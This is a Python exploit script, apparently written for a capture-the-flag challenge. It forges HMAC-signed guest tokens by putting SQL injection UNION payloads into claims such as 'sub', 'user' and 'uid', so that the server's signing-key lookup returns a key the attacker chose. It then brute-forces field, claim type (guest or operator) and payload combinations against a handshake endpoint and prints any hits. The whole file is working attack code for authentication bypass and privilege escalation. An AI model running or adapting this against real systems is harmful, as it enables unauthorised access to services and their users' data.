#!/usr/bin/env python3
"""SQLi in the 'sub' (and user/uid) claim for signing-key lookup, Continuum-style.
Sign the forged payload with the UNION-selected key; 200 at handshake = HIT."""
import sys, json, base64, hmac, hashlib, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})
def tok_of(claims, key):
    p = json.dumps(claims, separators=(",", ":")).encode()
    return b64u(p) + "." + b64u(hmac.new(key, p, hashlib.sha256).digest())

def main():
    now = int(time.time())
    TPL = ["' UNION SELECT '{K}' -- ", "' UNION SELECT '{K}' -- -", "x' UNION SELECT '{K}' -- ",
           "' UNION SELECT 1,'{K}' -- ", "' UNION SELECT '{K}','{K}' -- ",
           "' OR 1=1 UNION SELECT '{K}' -- "]
    # first a sanity check of the real token path
    st, hd, b = gw.http_post_json("/api/session", {}); real = json.loads(b)["guest_token"]
    st, hd, b = hs(real); print("sanity", st, flush=True)
    time.sleep(0.8)
    n = 0
    for field in ["sub", "user", "uid", "id", "email", "iss", "aud", "name", "account"]:
        for claimtype in ["guest", "operator"]:
            for key in ["mykey42", "test"]:
                for i, tm in enumerate(TPL):
                    if claimtype == "guest":
                        claims = {"typ": "guest", "sub": "guest-x", "iat": now}
                    else:
                        claims = {"typ": "operator", "sub": "operator", "iat": now}
                    claims[field] = tm.format(K=key)
                    t = tok_of(claims, key.encode())
                    st, hd, b = hs(t)
                    n += 1
                    if st != 400:
                        print("HIT!!!", field, claimtype, key, i, "=>", st, b[:200], flush=True)
                    time.sleep(0.55)
        print("done field", field, "n", n, flush=True)
    print("DONE n", n, flush=True)

if __name__ == '__main__':
    main()
